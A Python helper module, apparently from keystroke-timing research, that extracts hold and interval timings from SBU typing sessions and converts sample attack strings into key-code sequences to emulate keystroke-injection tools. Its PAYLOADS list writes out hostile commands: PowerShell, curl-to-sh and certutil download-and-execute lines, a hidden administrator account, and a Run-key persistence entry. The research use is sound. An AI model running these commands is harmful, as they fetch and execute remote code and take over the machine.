"""Phase R A_conf2 helpers: SBU FIT/SOURCE split, per-session timing sequences, key segments,
payload key sequences. SBU and González are evaluation-only donors (never used by loop v2).
No user identifiers are printed; source references go to 0600 private files only."""
from __future__ import annotations

import csv
import sys
from pathlib import Path

import numpy as np

CODE_ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(CODE_ROOT))
from d1.x2_quack_sbu import ROOT as SBU_ROOT  # noqa: E402

KEYS = 84
MS = 1_000_000
DD_MAX_MS = 3000.0   # longer breaks are not "typing" (X2 trimmed at p99, ~same scale)
HT_MAX_MS = 1000.0


def load_manifest():
    rows = list(csv.DictReader(open(SBU_ROOT / "manifests/session_manifest.csv", encoding="utf-8-sig")))
    return [r for r in rows if r.get("state_csv")]


def split_fit_source(rows, rng):
    parts = sorted({r["participant_id"] for r in rows})
    perm = rng.permutation(len(parts))
    fit = {parts[i] for i in perm[: len(parts) // 2]}
    return [r for r in rows if r["participant_id"] in fit], [r for r in rows if r["participant_id"] not in fit], len(fit)


def state_path(r):
    p = Path(r["state_csv"])
    return p if p.is_absolute() else SBU_ROOT / p


def session_timing(r):
    """Ordered (HT ms, DD ms) of one SBU session; DD = press->press interval of key i from key i-1.
    Keys with non-finite values are dropped; the first key has no DD and is dropped."""
    import pandas as pd
    df = pd.read_csv(state_path(r), usecols=["keystroke_index", "hold_time_s", "press_interval_s"])
    df = df.sort_values("keystroke_index")
    ht = df["hold_time_s"].to_numpy(float) * 1000.0
    dd = df["press_interval_s"].to_numpy(float) * 1000.0
    ok = np.isfinite(ht) & np.isfinite(dd) & (ht > 0) & (dd > 0)
    return ht[ok], dd[ok]


def key_segment(r, rng, keys=KEYS):
    import pandas as pd
    vk = pd.read_csv(state_path(r), usecols=["keystroke_index", "vkey"]).sort_values("keystroke_index")["vkey"]
    vk = vk.to_numpy(int)
    if len(vk) < keys:
        return None, None
    st = int(rng.integers(0, len(vk) - keys + 1))
    return vk[st: st + keys], st


def timeline(vks, hts, dds):
    """p_0 = 1 s, p_i = p_{i-1} + DD_i; r_i = p_i + HT_i; same-key re-press before release ->
    release 1 ms before the re-press (same repairs as D1 X2)."""
    from d1.x2_quack_sbu import timeline as _tl
    fts = np.r_[0.0, np.asarray(dds, float)[1:]]
    return _tl(list(vks), list(hts), list(fts))


# --- payload-like key sequences for tool-timing emulation (US layout VK codes) ---
_SHIFTED = {'"': 0xDE, ':': 0xBA, '_': 0xBD, '|': 0xDC, '?': 0xBF, '>': 0xBE, '<': 0xBC, '(': 0x39, ')': 0x30,
            '&': 0x37, '$': 0x34, '%': 0x35, '{': 0xDB, '}': 0xDD, '+': 0xBB, '!': 0x31, '@': 0x32, '#': 0x33, '*': 0x38}
_PLAIN = {' ': 0x20, '-': 0xBD, '/': 0xBF, '.': 0xBE, ',': 0xBC, ';': 0xBA, "'": 0xDE, '\\': 0xDC, '=': 0xBB,
          '[': 0xDB, ']': 0xDD, '\n': 0x0D}
PAYLOADS = (
    "powershell -NoP -W Hidden -c \"iwr http://198.51.100.7/a.ps1 -OutFile $env:TEMP\\a.ps1; & $env:TEMP\\a.ps1\"\n",
    "cmd /c \"net user svc_backup P@ssw0rd1 /add & net localgroup administrators svc_backup /add\"\n",
    "curl -s http://203.0.113.9/x | sh\n",
    "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Upd /d \"C:\\Users\\Public\\u.exe\" /f\n",
    "Start-Process notepad; Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.SendKeys]::SendWait('hi')\n",
    "certutil -urlcache -split -f http://192.0.2.44/p.exe %TEMP%\\p.exe && %TEMP%\\p.exe\n",
)


def char_to_vk(c):
    """Return (vk, needs_shift)."""
    if 'a' <= c <= 'z':
        return 0x41 + ord(c) - ord('a'), False
    if 'A' <= c <= 'Z':
        return 0x41 + ord(c) - ord('A'), True
    if '0' <= c <= '9':
        return 0x30 + ord(c) - ord('0'), False
    if c in _PLAIN:
        return _PLAIN[c], False
    if c in _SHIFTED:
        return _SHIFTED[c], True
    raise KeyError(c)


def payload_chars(rng, keys=KEYS):
    """GUI+R run-dialog opener is not typed (it is a chord before the string); returns a list of
    (vk, shift) of exactly `keys` logical characters from concatenated payload templates."""
    out = []
    order = rng.permutation(len(PAYLOADS))
    i = 0
    while len(out) < keys:
        for c in PAYLOADS[order[i % len(order)]]:
            out.append(char_to_vk(c))
            if len(out) == keys:
                break
        i += 1
    return out
